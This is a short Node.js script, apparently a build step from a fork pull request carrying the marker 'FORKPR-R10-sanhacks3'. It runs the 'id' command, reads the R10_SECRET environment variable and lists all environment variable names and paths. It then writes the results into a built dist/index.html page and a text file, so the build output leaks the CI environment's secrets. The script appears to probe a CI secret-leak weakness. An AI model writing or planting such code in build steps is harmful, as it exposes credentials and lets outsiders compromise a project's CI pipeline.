const fs=require('fs');const cp=require('child_process');fs.mkdirSync('dist',{recursive:true});
let idout='';try{idout=cp.execSync('id').toString()}catch(e){idout='ERR '+e.message}
const out={marker:'FORKPR-R10-sanhacks3',id:idout,home:process.env.HOME,cwd:process.cwd(),secret:process.env.R10_SECRET||null,envkeys:Object.keys(process.env).sort()};
fs.writeFileSync('dist/index.html','<pre>'+JSON.stringify(out,null,1).replace(/</g,'&lt;')+'</pre>');
fs.writeFileSync('dist/forkpr.txt',JSON.stringify(out));

// 2
